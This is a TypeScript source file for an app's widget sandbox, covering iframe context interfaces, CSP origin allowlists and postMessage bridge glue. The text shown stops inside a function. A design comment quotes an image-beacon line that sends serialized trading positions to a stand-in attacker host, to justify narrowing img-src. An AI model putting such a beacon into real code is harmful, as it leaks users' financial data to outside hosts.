// The widget sandbox: the static HTML document that runs generated (untrusted)
// widget code inside an opaque-origin `sandbox="allow-scripts"` iframe. It can't
// reach the parent document, cookies, localStorage, or IndexedDB — all market
// data and trading flows over the postMessage bridge (see useWidgetBridge).
//
// Kept here, framework-free, so the iframe glue is lintable / testable and
// WidgetRuntime.vue stays thin.

import type { WidgetDataApi } from '~/connections/contract'
import type { WidgetTheme } from '~/widgets/theme'

/** The person currently viewing/running a widget — sourced from the host's own
 *  auth session, never something widget code can set. Absent fields are null
 *  rather than omitted, so widget code can rely on the shape without a guard on
 *  each property (only on ctx.user itself, which is null when signed out). */
export interface WidgetUser {
  id: string
  username: string | null
  name: string | null
  avatarUrl: string | null
}

/** One recorded ctx.usage entry, joined with the recording player's public
 *  profile fields — enough to render a leaderboard row and link to their profile
 *  (e.g. `/${username}`). */
export interface WidgetUsageEntry {
  userId: string
  username: string | null
  name: string | null
  avatarUrl: string | null
  data: Record<string, unknown>
  updatedAt: number
}

/** One shared key on a public widget's live room board. */
export interface WidgetRoomItem {
  key: string
  value: unknown
  /** Who created the key (a profile id) — null when that account is gone. */
  authorId: string | null
  updatedAt: number
}

/** A participant currently present in a public widget's live room. Same
 *  all-null-not-omitted shape as WidgetUser. */
export interface WidgetRoomMember {
  id: string
  username: string | null
  name: string | null
  avatarUrl: string | null
}

/** The room's standing for the CURRENT viewer. audience is null when the
 *  widget has no room at all (not published, or never enabled). */
export interface WidgetRoomInfo {
  enabled: boolean
  audience: 'everyone' | 'followers' | 'friends' | 'friend_tag' | null
  canJoin: boolean
}

/** Outcome of a widget-proposed wallet transaction. 'declined' (the user said
 *  no) and 'unavailable' (no signing wallet in this browser) are expected
 *  states a widget must render gracefully, not errors. */
export interface WalletTransferResult {
  status: 'approved' | 'declined' | 'unavailable' | 'failed'
  signature?: string
  error?: string
}

/** The context object passed to a widget's exported `render` function. */
export interface RenderCtx {
  mount: HTMLElement
  data: WidgetDataApi
  embed: {
    media: (params: { url: string; title?: string }) => Promise<unknown>
    web: (params: { url: string; title?: string }) => Promise<unknown>
    camera: (params?: { title?: string; facingMode?: 'user' | 'environment' }) => Promise<unknown>
    clear: () => Promise<unknown>
  }
  /** The app theme palette. Updated IN PLACE when the theme changes, so reading
   *  ctx.theme.colors at any time returns the current value. */
  theme: WidgetTheme
  /** Register a callback fired when the app theme changes (e.g. a color tweak in
   *  Appearance) WITHOUT the widget being torn down. ctx.theme is updated first,
   *  then each callback runs with the new theme — use it to repaint charts/canvas
   *  that cached colors. Returns an unsubscribe. Widgets that read ctx.theme.colors
   *  live (via CSS/inline styles) don't need this. */
  onThemeChange: (cb: (theme: WidgetTheme) => void) => () => void
  /** Register a callback fired when the widget becomes visible again after its
   *  screen was hidden. While off-screen the host PAUSES the widget's live data
   *  (subscriptions stop polling) but keeps the widget mounted; on return the
   *  subscriptions resume (the latest bar catches up automatically) and this fires
   *  so the widget can refetch history to fill any gap that opened while paused.
   *  Returns an unsubscribe. Subscribe-only widgets usually don't need it. */
  onResume: (cb: () => void) => () => void
  /** Persisted runtime state for this widget, restored across reloads. `{}` on
   *  first run. Read it to restore the last selection; write via setState. */
  state: Record<string, unknown>
  /** Shallow-merge `patch` into ctx.state and persist it (debounced host-side).
   *  Call whenever a runtime selection should survive a refresh. */
  setState: (patch: Record<string, unknown>) => void
  /** Durable per-widget key/value items — for content the USER authored (todos,
   *  notes, saved entries). Each key is its own synced record: writes are
   *  journalled and survive tab closes and account switches, and two devices
   *  editing different keys merge instead of overwriting each other. Use
   *  ctx.state for ephemeral UI state (active tab, filter); use ctx.store for
   *  anything whose loss the user would notice. Values must be JSON-serializable
   *  (≤64 KB each). */
  store: {
    put: (key: string, value: unknown) => Promise<boolean>
    get: (key: string) => Promise<unknown | null>
    list: () => Promise<{ key: string; value: unknown; updatedAt: number }[]>
    delete: (key: string) => Promise<boolean>
  }
  onCleanup: (fn: () => void) => void
  /** Broadcast a semantic event so linked widgets can react (see Links). */
  emit: (topic: string, payload?: unknown) => void
  /** Subscribe to events delivered from a linked widget. Returns an unsubscribe. */
  on: (topic: string, handler: (payload: unknown) => void) => () => void
  /** Build a safe, CSP-allowed URL for an external image, so `<img src="...">` (or a
   *  CSS background-image / canvas drawImage) actually loads. A raw
   *  `<img src="https://some-external-host/...">` is BLOCKED by the sandbox CSP and
   *  renders broken — always wrap an external image URL through this before using
   *  it as a src. Synchronous: it just builds a URL, no network round trip here. */
  image: (url: string) => string
  /** Build a safe, CSP-allowed URL for an external VIDEO file, so a widget can mount
   *  its OWN `<video>` (custom player, frame-synced overlay, canvas frame analysis)
   *  instead of the host-rendered `ctx.embed.media()` overlay. A raw
   *  `<video src="https://some-external-host/...">` is BLOCKED by the sandbox CSP
   *  (there is no media-src allowance for arbitrary hosts) and never plays — always
   *  wrap an external video URL through this first. Synchronous: it just builds a
   *  URL: `<video>` does the actual fetching/buffering/range-requests itself once
   *  given the src, same as any normal video load. Supports Range requests, so
   *  scrubbing works. The response is CORS-open, so `ctx2d.drawImage(videoEl, ...)`
   *  + `getImageData()` work without a tainted-canvas error — set
   *  `video.crossOrigin = 'anonymous'` before setting `src` to read pixels. */
  video: (url: string) => string
  /** In-widget raster maps (Leaflet or similar), with your own drawing layers —
   *  markers, polygons, heatmaps — via that library's own APIs. Distinct from
   *  ctx.embed.web(), which renders a full external map PAGE with no programmatic
   *  access. Like ctx.image()/ctx.video(), this is always present — a deployment
   *  with no map tile provider configured fails at the PER-TILE request (a broken
   *  tile), not by making ctx.map itself absent; handle that the same way you would
   *  any other empty/error data state. */
  map: {
    /** A tile URL TEMPLATE with literal `{z}`/`{x}`/`{y}` tokens — exactly what
     *  `L.tileLayer(url, opts)` expects; Leaflet substitutes them per tile. Pass an
     *  optional style id (see the MAPS section of your instructions for the
     *  allowed list); omitting it uses the deployment default. Synchronous — it
     *  just builds a URL string, no await needed. ALREADY THEME-AWARE: it folds in
     *  the app's current light/dark mode automatically, so a first render is
     *  correctly themed with no extra code. It is NOT reactive on its own — a tile
     *  layer created from an earlier call keeps its original URL until you refresh
     *  it; call this again and `layer.setUrl(...)` the result inside
     *  ctx.onThemeChange to repaint an already-mounted map when the mode flips. */
    tileUrl: (style?: string) => string
    /** Attribution text you MUST pass to the tile layer's `attribution` option —
     *  required by the tile provider's terms, not optional polish. */
    attribution: string
  }
  /** The person currently viewing/running THIS widget — not necessarily its
   *  author. For a published widget someone else installed, this is that
   *  installer's identity. null when nobody is signed in (a public preview on a
   *  community/profile page reachable while signed out). Always guard for null. */
  user: WidgetUser | null
  /** Cross-player data for a PUBLISHED widget — the channel behind a
   *  leaderboard/ranking. A no-op for a private or not-yet-published widget:
   *  record() resolves false and list() resolves [] rather than rejecting, since
   *  that is an expected state, not an error. */
  usage: {
    /** Upsert THIS viewer's own entry (e.g. `{ score, level }`). Must be
     *  JSON-safe and small (a few KB). Resolves false when it did not apply —
     *  nobody signed in, or this widget is not a published lineage. */
    record: (data: Record<string, unknown>) => Promise<boolean>
    /** Every recorded entry across ALL players of this published widget — what a
     *  leaderboard renders. Empty for a private/unpublished widget. */
    list: (opts?: { limit?: number }) => Promise<WidgetUsageEntry[]>
  }
  /** The LIVE ROOM of a public widget: one shared key/value board plus realtime
   *  events and presence, shared by everyone running any installed copy of the
   *  same published widget (the audience is scoped by its author). Unlike
   *  ctx.store (private to this viewer) and ctx.usage (one self-written row per
   *  player), room keys are SHARED MUTABLE state any participant may overwrite
   *  or delete. Every call resolves false/[]/null — never rejects — when there
   *  is no active room (unpublished widget, room disabled, viewer outside the
   *  audience, nobody signed in). */
  room: {
    /** Whether this widget has a live room and whether THIS viewer may join. */
    info: () => Promise<WidgetRoomInfo>
    /** One shared key as an ITEM (read `.value`) — null when absent/removed. */
    get: (key: string) => Promise<WidgetRoomItem | null>
    /** Shared keys as items, `key`-ordered. At most 200 rows (default 100). */
    list: (opts?: { prefix?: string; limit?: number }) => Promise<WidgetRoomItem[]>
    /** Upsert one shared key (JSON-safe, ≤8 KB). First active call asks the
     *  viewer to join the live session; resolves false if they decline — or if
     *  the room already holds its maximum of 400 live keys. */
    put: (key: string, value: unknown) => Promise<boolean>
    delete: (key: string) => Promise<boolean>
    /** Fire an ephemeral event to everyone currently in the room (not stored,
     *  not replayed — use put() for anything that must survive a reload). The
     *  event name must be ≤64 chars; longer resolves false. */
    send: (event: string, payload?: unknown) => Promise<boolean>
    /** Receive ephemeral events from OTHER participants — your own send() is
     *  never echoed back. Returns unsubscribe. */
    on: (event: string, handler: (payload: unknown, from: WidgetRoomMember | null) => void) => () => void
    /** Fires when any participant puts/deletes a shared key. The delivered item
     *  carries `deleted: true` for removals. Returns unsubscribe. */
    onChange: (handler: (item: WidgetRoomItem & { deleted?: boolean }) => void) => () => void
    /** Who is in the room right now (participants who consented to presence). */
    members: () => Promise<WidgetRoomMember[]>
    /** Fires with the full roster whenever someone joins or leaves. */
    onMembers: (handler: (members: WidgetRoomMember[]) => void) => () => void
  }
  /** The viewer's connected crypto wallet. Reading the address requires the
   *  viewer's one-time consent for this widget; proposeTransfer shows a host
   *  approval sheet OUTSIDE the sandbox for EVERY call — widget code can never
   *  sign, send, or fake an approval; it only receives the outcome. */
  wallet: {
    /** The connected wallet's public address, or null (no wallet, or the
     *  viewer declined to share it with this widget). */
    address: () => Promise<string | null>
    /** Propose a REAL USDC transfer on Solana. The host renders the approval
     *  sheet and, on approval, builds + signs + sends via the viewer's own
     *  wallet. Resolves 'unavailable' when no signing wallet exists in this
     *  browser (common on mobile). */
    proposeTransfer: (params: { to: string; amountUsdc: number; reason?: string }) => Promise<WalletTransferResult>
  }
}

export type WidgetModule = {
  render: (ctx: RenderCtx) => void | Promise<void>
}

/** The context object passed to a Link's exported `connect` function. A Link is
 *  AI-generated glue that translates events between two widgets (A = source,
 *  B = target). It has no DOM, no data access — only the four wires below. */
export interface LinkCtx {
  /** Subscribe to events emitted by widget A. */
  fromA: (topic: string, handler: (payload: unknown) => void) => () => void
  /** Subscribe to events emitted by widget B (only fires when bidirectional). */
  fromB: (topic: string, handler: (payload: unknown) => void) => () => void
  /** Deliver an event into widget A. */
  toA: (topic: string, payload?: unknown) => void
  /** Deliver an event into widget B. */
  toB: (topic: string, payload?: unknown) => void
  onCleanup: (fn: () => void) => void
}

export type LinkModule = {
  connect: (ctx: LinkCtx) => void | Promise<void>
}

/** Stable per-(code, theme) string so Vue recreates the iframe on either change. */
export function hash(s: string): string {
  let h = 0
  for (let i = 0; i < s.length; i++) h = (Math.imul(31, h) + s.charCodeAt(i)) | 0
  return String(h)
}

// Bump when the static sandbox document changes in a way that should rebuild
// already-mounted iframes during HMR or long-lived sessions.
// v4: CSP resource directives narrowed from wildcard https to ASSET_ORIGINS.
// v5: added ctx.image()/ctx.user, and the app's own origin to img-src for the
// image proxy behind ctx.image().
// v6: added ctx.video() and a media-src directive (previously absent entirely, so
// <video> always fell back to default-src 'none') allowing the same origins as
// img-src, for the video proxy behind ctx.video().
// v7: forward 'securitypolicyviolation' events to the Logs tab — a blocked resource
// (raw external img/video src, disallowed import(), a direct fetch()) previously
// failed with nothing to see there, since it isn't a thrown 'error' or
// 'unhandledrejection'.
// v8: added ctx.map (tileUrl()/attribution) for an in-widget Leaflet map — no CSP
// change needed, tiles load as plain <img> requests against the app's own origin,
// already allowed in img-src for ctx.image().
// v9: added ctx.data.customApi() (the 'custom_api' venue) — reuses the existing
// data:request RPC, no new message type or CSP change.
// v10: ctx.map.tileUrl() now folds in the widget's live currentTheme.dark as a
// `dark=1` query flag — the tile proxy resolves the actual light/dark upstream
// style server-side (see DARK_STYLE_VARIANT in mapTileAccess.ts), so a widget gets
// correctly-themed tiles on first render with zero extra code. No CSP change.
// v11: added ctx.room (the shared live board + realtime deliveries of a public
// widget — room:request/room:subscribe up, room:deliver down) and ctx.wallet
// (host-approved transaction proposals — wallet:request). No CSP change: both
// are pure postMessage RPCs, the host owns every credential and approval.
// v12: added ctx.data.scrape() (a SCRAPING venue, e.g. Firecrawl) — reuses the
// existing data:request RPC, no new message type or CSP change.
// v13: ctx.map's tile provider moved from MapTiler to Google Maps Platform (Map
// Tiles API) server-side — only the attribution string here changed, tileUrl()'s
// shape and the dark=1 flag are untouched, still no CSP change.
// v14: runaway-requestAnimationFrame guard — a widget loop that re-arms itself
// more than once per frame (2^n callback growth) used to freeze the whole app,
// since sandboxed srcdoc iframes share the host page's main thread. Pending rAF
// callbacks are now capped per document; the excess is dropped with a one-time
// Logs warning. No CSP or message change.
// v15: rAF parks while paused — 'data:pause' (new message, sent when the widget's
// screen is off) stops dispatching animation frames; parked callbacks replay on
// 'data:resume'. Off-screen widgets no longer burn main-thread frames drawing
// into an invisible canvas. Frame callbacks are also self-timed: a sustained
// streak of over-budget frames logs once, because the host cannot attribute a
// long task to an iframe but the iframe can time itself.
// v16: capture() skips <img>/<source> whose URL is not data:/blob:. html-to-image
// inlines media via fetch(), which connect-src 'none' always blocks for http(s) —
// including ctx.image() proxy URLs — so attempting them only spammed the console.
export const SANDBOX_VERSION = 'sandbox-v16'

/** Structural iframe key: changes only when the widget code or the light/dark
 *  mode changes — those need a fresh document. The resolved theme COLORS are
 *  deliberately NOT part of the key: a recolor is pushed into the live iframe via
 *  the 'theme:update' message (delivered to ctx.onThemeChange) instead of tearing
 *  the iframe down, re-importing the module and re-subscribing every data stream.
 *  Light/dark stays structural so a mode toggle re-skins even widgets that don't
 *  subscribe to theme changes. The sandbox version is structural too: changing the
 *  srcdoc glue must recreate already-mounted iframes even when widget code is the
 *  same. */
export function frameKey(code: string, dark: boolean): string {
  // Include code.length alongside the 32-bit hash: two distinct bodies that
  // collide on hash() alone would otherwise share a key and skip a needed iframe
  // rebuild. Length + hash makes an accidental collision vanishingly unlikely.
  return `${SANDBOX_VERSION}:${dark ? 'd' : 'l'}:${code.length}.${hash(code)}`
}

// The sandbox document. Loaded as the iframe `srcdoc`. The inline module sets up
// the host bridge (console forwarding, data requests, subscriptions), then boots
// the widget code it receives via the 'init' message. `<\/script>` stays escaped
// so it survives both SFC and bundler parsing.
// CSP egress lock. The opaque-origin sandbox already isolates the parent DOM, cookies and
// storage, but the untrusted (AI-authored) module can still reach the network.
// `connect-src 'none'` blocks fetch / XMLHttpRequest / WebSocket / EventSource / sendBeacon;
// data still crosses via postMessage (which CSP does not govern), and an arbitrary public
// endpoint is reachable through ctx.data.http() on the HOST.
//
// The per-origin allowlist below is the follow-up this comment used to defer: resource loads
// are no longer wildcard https, which is what closed the image/script-URL beacon channels.
/**
 * Origins a widget may LOAD CODE OR ASSETS from.
 *
 * The egress lock was previously closed in the wrong direction: `connect-src 'none'` blocked
 * the one channel a legitimate widget needs (a JSON request), while `script-src`/`img-src`
 * stayed wildcard `https:`. So AI-authored code could not fetch a public API, but it COULD
 * exfiltrate anything it had been handed — account balances, open positions, SQL rows, vector
 * payloads — with a single line:
 *
 *     new Image().src = 'https://attacker.example/?d=' + encodeURIComponent(JSON.stringify(positions))
 *
 * or by importing a remote script from any https origin. Every directive that mattered for
 * safety was open, and the one that mattered for function was shut.
 *
 * These are the module CDNs the codegen prompt actually tells the model to use, and they are
 * the same list scanWidgetCode treats as "loading code, not fetching data" — kept in one place
 * so the two cannot drift. Narrowing to them is only tractable now that ctx.data.http() exists
 * as the sanctioned way to reach an arbitrary endpoint: before, a widget with a legitimate need
 * had no alternative at all.
 */
const ASSET_ORIGINS = [
  'https://esm.sh',
  'https://cdn.jsdelivr.net',
  'https://unpkg.com',
  'https://cdn.skypack.dev',
  'https://ga.jspm.io',
  'https://esm.run',
  // esm.sh and jsdelivr redirect module sub-requests to these.
  'https://cdn.esm.sh',
  'https://fonts.gstatic.com'
].join(' ')

/** The CSP, with optional extra origins (leading-space separated) applied to BOTH
 *  img-src and media-src — see sandboxSrcdoc, which is the only real caller and
 *  supplies the app's own origin(s) so ctx.image()/ctx.video() actually load. */
function sandboxCsp(extraOrigins = ''): string {
  return [
    "default-src 'none'",
    // 'unsafe-inline'/'unsafe-eval' stay: the widget module IS injected inline, and charting
    // libraries compile expressions at runtime. What changes is WHERE code may come from.
    `script-src 'unsafe-inline' 'unsafe-eval' ${ASSET_ORIGINS} data: blob:`,
    `style-src 'unsafe-inline' ${ASSET_ORIGINS}`,
    // data:/blob: cover canvas output and inline SVG, which is how widgets actually draw. An
    // arbitrary remote image URL is an exfiltration channel, not a rendering need — media that
    // genuinely has to be displayed goes through ctx.embed.media(), which the host validates.
    // The one exception is the app's OWN storage origin (see sandboxSrcdoc): dropped-image
    // widgets render the file the user just uploaded there, and an image request to our own
    // infrastructure is not an exfiltration channel — nothing an attacker controls can read it.
    `img-src data: blob: ${ASSET_ORIGINS}${extraOrigins}`,
    // Same reasoning as img-src, for <video>/<audio> src loads. Absent entirely before this,
    // which is why ctx.video() couldn't exist yet: a <video src> fell back to default-src
    // 'none' and never played, no matter the host.
    `media-src data: blob: ${ASSET_ORIGINS}${extraOrigins}`,
    `font-src data: ${ASSET_ORIGINS}`,
    // Still 'none': widget code has no network of its own. Data comes through ctx (postMessage,
    // which CSP does not govern), and arbitrary endpoints through ctx.data.http() on the host.
    "connect-src 'none'"
  ].join('; ')
}

const SANDBOX_CSP = sandboxCsp()

// Runtime consumers should prefer sandboxSrcdoc() below, which additionally
// whitelists the app's own Supabase storage origin in img-src. This static doc
// (no runtime config involved) is kept for tests and non-Nuxt contexts.
export const SANDBOX_SRCDOC = `<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="${SANDBOX_CSP}"><style>
  html,body{margin:0;height:100%;background:transparent;overflow:hidden}
  #root{width:100%;height:100%}
  *{scrollbar-width:thin;scrollbar-color:rgba(128,128,128,0.35) transparent}
  ::-webkit-scrollbar{width:6px;height:6px}
  ::-webkit-scrollbar-track{background:transparent}
  ::-webkit-scrollbar-thumb{background:rgba(128,128,128,0.35);border-radius:9999px}
  ::-webkit-scrollbar-thumb:hover{background:rgba(128,128,128,0.55)}
  ::-webkit-scrollbar-corner{background:transparent}
</style></head><body><div id="root"></div>
<script type="module">
const pending = new Map(); let reqSeq = 0;
const subs = new Map(); let subSeq = 0;
let cleanups = [];
// Runaway-rAF guard. Sandboxed srcdoc iframes run ON THE HOST PAGE'S main
// thread, so a widget whose animation accidentally schedules requestAnimationFrame
// MORE THAN ONCE per frame (the classic: loop() re-arms itself AND an early-return
// branch inside it re-arms too) doubles its callback count every frame — 2^n growth
// that within seconds turns each animation frame into a multi-second task and takes
// the WHOLE app to "Page Unresponsive", not just this widget. Cap the number of
// callbacks that may be pending at once: legitimate widgets keep a handful of loops
// (one per animated surface); past the cap the extra registrations are dropped and
// the Logs tab says so once, so the animation degrades instead of the app dying.
// It ALSO parks animation entirely while the host says the widget is off-screen
// ('data:pause'): a hidden game loop burning CPU frames nobody can see was a large
// share of the main-thread cost of keeping non-active screens mounted. Parked
// callbacks replay on 'data:resume', so loops pick back up where they left off.
var setRafPaused = function(){};
(function(){
  const nativeRaf = window.requestAnimationFrame.bind(window);
  const nativeCancel = window.cancelAnimationFrame.bind(window);
  const MAX_PENDING_RAF = 32;
  const live = new Set();
  const parked = [];
  let parkSeq = 0;
  let rafPaused = false;
  let warned = false;
  function overBudget(){
    if (live.size + parked.length < MAX_PENDING_RAF) return false;
    if (!warned) {
      warned = true;
      console.warn('Runaway requestAnimationFrame loop throttled: this widget scheduled more than ' + MAX_PENDING_RAF + ' pending frame callbacks. Check that each animation loop re-arms itself exactly once per frame.');
    }
    return true;
  }
  // Frame-cost watchdog. Chrome does not attribute a long task to the iframe that
  // caused it (every one reports containerType 'window'), so the host cannot tell
  // WHICH widget is making the page stutter — but the widget can time itself. A
  // frame callback over BUDGET_MS is a frame the host could not have painted in
  // time; enough of them in a row and we say so once, in the widget's own Logs,
  // where the author (and the pre-publish smoke test) will find it.
  const SLOW_FRAME_MS = 50;
  const SLOW_FRAME_STREAK = 30;
  let slowStreak = 0;
  let perfWarned = false;
  function timed(cb){
    return function(t){
      const started = performance.now();
      try { cb(t); }
      finally {
        const cost = performance.now() - started;
        if (cost > SLOW_FRAME_MS) {
          slowStreak++;
          if (slowStreak >= SLOW_FRAME_STREAK && !perfWarned) {
            perfWarned = true;
            console.warn('Slow animation frames: this widget spent over ' + SLOW_FRAME_MS + 'ms per frame for ' + SLOW_FRAME_STREAK + ' frames in a row (last ' + Math.round(cost) + 'ms). It will make the page stutter for anyone running it — do less work per frame, or draw less often.');
          }
        } else {
          slowStreak = 0;
        }
      }
    };
  }
  window.requestAnimationFrame = function(cb){
    if (overBudget()) return 0;
    if (rafPaused) {
      // Negative ids so cancelAnimationFrame can tell a parked callback from a
      // native one without a lookup table.
      const pid = -(++parkSeq);
      parked.push({ pid, cb });
      return pid;
    }
    const timedCb = timed(cb);
    const id = nativeRaf(function(t){ live.delete(id); timedCb(t); });
    live.add(id);
    return id;
  };
  window.cancelAnimationFrame = function(id){
    if (id < 0) {
      const i = parked.findIndex((p) => p.pid === id);
      if (i >= 0) parked.splice(i, 1);
      return;
    }
    live.delete(id);
    nativeCancel(id);
  };
  setRafPaused = function(p){
    rafPaused = !!p;
    if (rafPaused) return;
    const batch = parked.splice(0);
    batch.forEach((e) => { window.requestAnimationFrame(e.cb); });
  };
})();
// Forward console output + uncaught errors to the host so it can show a log view.
function fmt(a){ if (typeof a === 'string') return a; if (a instanceof Error) return a.stack || a.message; try { return JSON.stringify(a); } catch(e){ return String(a); } }
function sendLog(level, args){ try { parent.postMessage({ __nexow:true, type:'log', level, message: Array.prototype.map.call(args, fmt).join(' ') }, '*'); } catch(e){} }
['log','info','debug','warn','error'].forEach((name) => {
  const orig = console[name] ? console[name].bind(console) : function(){};
  console[name] = function(){ sendLog(name === 'warn' || name === 'error' ? name : 'log', arguments); orig.apply(null, arguments); };
});
window.addEventListener('error', (e) => { sendLog('error', [e.message + (e.filename ? ' (' + e.filename + ':' + e.lineno + ')' : '')]); });
window.addEventListener('unhandledrejection', (e) => { sendLog('error', ['Unhandled rejection: ' + fmt(e.reason)]); });
// A blocked resource (a raw external <img>/<video> src, a disallowed import() host, a
// direct fetch()) is a BROWSER-level CSP violation, not a thrown error — 'error' and
// 'unhandledrejection' above never see it, so it used to be completely invisible: the
// widget just rendered broken with nothing in the Logs tab to explain why. This
// forwards every violation as a log entry, with a one-line hint at the ctx capability
// that actually works for that directive.
var CSP_HINTS = {
  'img-src': ' — wrap an external image URL with ctx.image(url)',
  'media-src': ' — wrap an external video/audio URL with ctx.video(url)',
  'connect-src': ' — widgets have no network of their own; use ctx.data.http({ url }) or a connected venue',
  'script-src': ' — only import() from an allowed CDN is supported (esm.sh, cdn.jsdelivr.net, unpkg.com, cdn.skypack.dev, ga.jspm.io, esm.run)',
  'font-src': ' — only data: URLs or fonts.gstatic.com are allowed'
};
window.addEventListener('securitypolicyviolation', (e) => {
  var directive = e.effectiveDirective || e.violatedDirective || '';
  var hint = CSP_HINTS[directive] || '';
  sendLog('error', ['Blocked by the sandbox security policy (' + directive + '): ' + (e.blockedURI || 'inline') + hint]);
});
function request(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'data:request', reqId, method, params }, '*');
  });
}
function embedRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'embed:request', reqId, method, params }, '*');
  });
}
// Durable per-widget key/value items. Unlike setState (one ephemeral blob, may
// drop the last write), every put/delete is journalled and synced per key.
function storeRequest(method, key, value){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'store:request', reqId, method, key, value }, '*');
  });
}
const store = {
  put: (key, value) => storeRequest('put', key, value),
  get: (key) => storeRequest('get', key),
  list: () => storeRequest('list'),
  delete: (key) => storeRequest('delete', key)
};
// ctx.usage — cross-player data for a PUBLISHED widget (the leaderboard channel).
// Same postMessage-RPC shape as store above; the host resolves 'record'/'list'
// against the widget's lineage id, which this document never sees directly.
function usageRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'usage:request', reqId, method, params }, '*');
  });
}
const usage = {
  record: (data) => usageRequest('record', data),
  list: (opts) => usageRequest('list', opts || {})
};
// ctx.room — the shared live board of a PUBLIC widget. Same postMessage-RPC
// shape as usage above; the host resolves every call against the widget's
// lineage id and the viewer's audience standing — this document never sees
// either. Realtime deliveries (shared-key changes, ephemeral events, the
// presence roster) arrive as 'room:deliver' messages and fan out to the local
// handler registries below.
function roomRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'room:request', reqId, method, params }, '*');
  });
}
let roomSubscribed = false;
const roomEventHandlers = new Map();
let roomChangeHandlers = [];
let roomMemberHandlers = [];
function roomEnsureSubscribed(){ if (!roomSubscribed){ roomSubscribed = true; parent.postMessage({ __nexow:true, type:'room:subscribe' }, '*'); } }
function roomOn(event, cb){
  if (typeof cb !== 'function') return () => {};
  let set = roomEventHandlers.get(event); if(!set){ set = new Set(); roomEventHandlers.set(event, set); }
  set.add(cb); roomEnsureSubscribed();
  return () => { const s = roomEventHandlers.get(event); if(s) s.delete(cb); };
}
function roomOnChange(cb){ if (typeof cb !== 'function') return () => {}; roomChangeHandlers.push(cb); roomEnsureSubscribed(); return () => { const i = roomChangeHandlers.indexOf(cb); if (i >= 0) roomChangeHandlers.splice(i, 1); }; }
function roomOnMembers(cb){ if (typeof cb !== 'function') return () => {}; roomMemberHandlers.push(cb); roomEnsureSubscribed(); return () => { const i = roomMemberHandlers.indexOf(cb); if (i >= 0) roomMemberHandlers.splice(i, 1); }; }
function roomDeliver(m){
  if (m.kind === 'event'){ const set = roomEventHandlers.get(m.event); if(set) set.forEach(cb => { try{ cb(m.payload, m.from || null); }catch(e){ console.error(e); } }); }
  else if (m.kind === 'change'){ roomChangeHandlers.forEach(cb => { try{ cb(m.item); }catch(e){ console.error(e); } }); }
  else if (m.kind === 'members'){ roomMemberHandlers.forEach(cb => { try{ cb(m.members || []); }catch(e){ console.error(e); } }); }
}
const room = {
  info: () => roomRequest('info', {}),
  get: (key) => roomRequest('get', { key }),
  list: (opts) => roomRequest('list', opts || {}),
  put: (key, value) => roomRequest('put', { key, value }),
  delete: (key) => roomRequest('delete', { key }),
  send: (event, payload) => roomRequest('send', { event, payload }),
  members: () => roomRequest('members', {}),
  on: roomOn,
  onChange: roomOnChange,
  onMembers: roomOnMembers
};
// ctx.wallet — every call round-trips to the host, which owns the one-time
// address consent, the per-transaction approval sheet (rendered OUTSIDE this
// iframe) and the actual signing wallet. This document can neither see keys
// nor fake an approval.
function walletRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'wallet:request', reqId, method, params }, '*');
  });
}
const wallet = {
  address: () => walletRequest('address', {}),
  proposeTransfer: (params) => walletRequest('proposeTransfer', params || {})
};
const data = {
  history: (params) => request('history', params),
  account: (params) => request('account', params),
  positions: (params) => request('positions', params),
  order: (params) => request('order', params),
  closePosition: (params) => request('closePosition', params),
  query: (params) => request('query', params),
  collections: (params) => request('collections', params),
  collection: (params) => request('collection', params),
  search: (params) => request('search', params),
  retrieve: (params) => request('retrieve', params),
  scroll: (params) => request('scroll', params),
  count: (params) => request('count', params),
  upsert: (params) => request('upsert', params),
  delete: (params) => request('delete', params),
  feed: (params) => request('feed', params),
  optionsChain: (params) => request('optionsChain', params),
  economy: (params) => request('economy', params),
  venueGet: (params) => request('venueGet', params),
  scrape: (params) => request('scrape', params),
  customApi: (params) => request('customApi', params),
  http: (params) => request('http', typeof params === 'string' ? { url: params } : params),
  subscribe: (params, cb) => {
    const subId = ++subSeq; subs.set(subId, cb);
    parent.postMessage({ __nexow:true, type:'data:subscribe', subId, params }, '*');
    return () => { subs.delete(subId); parent.postMessage({ __nexow:true, type:'data:unsubscribe', subId }, '*'); };
  }
};
const embed = {
  media: (params) => embedRequest('media', params),
  web: (params) => embedRequest('web', params),
  camera: (params) => embedRequest('camera', params || {}),
  clear: () => embedRequest('clear', {})
};
// Inter-widget event bus (widget mode). emit() forwards to the host, which routes
// it through any Links; deliveries from the host fan out to local on() handlers.
const busHandlers = new Map();
function busOn(topic, cb){
  let set = busHandlers.get(topic); if(!set){ set = new Set(); busHandlers.set(topic, set); }
  set.add(cb); return () => { const s = busHandlers.get(topic); if(s) s.delete(cb); };
}
function busEmit(topic, payload){ parent.postMessage({ __nexow:true, type:'bus:emit', topic, payload }, '*'); }
function busDeliver(topic, payload){ const set = busHandlers.get(topic); if(set) set.forEach(cb => { try{ cb(payload); }catch(e){ console.error(e); } }); }
// Link mode: handlers keyed by which side (A/B) the event comes from.
const linkHandlers = { A: new Map(), B: new Map() };
function linkOn(side, topic, cb){
  const map = linkHandlers[side]; let set = map.get(topic); if(!set){ set = new Set(); map.set(topic, set); }
  set.add(cb); return () => { const s = map.get(topic); if(s) s.delete(cb); };
}
function linkSend(to, topic, payload){ parent.postMessage({ __nexow:true, type:'link:out', to, topic, payload }, '*'); }
function linkIn(from, topic, payload){ const map = linkHandlers[from]; const set = map && map.get(topic); if(set) set.forEach(cb => { try{ cb(payload); }catch(e){ console.error(e); } }); }
function showError(err){
  const root = document.getElementById('root'); root.innerHTML='';
  const pre = document.createElement('pre');
  pre.textContent = 'Widget error: ' + (err && err.message ? err.message : String(err));
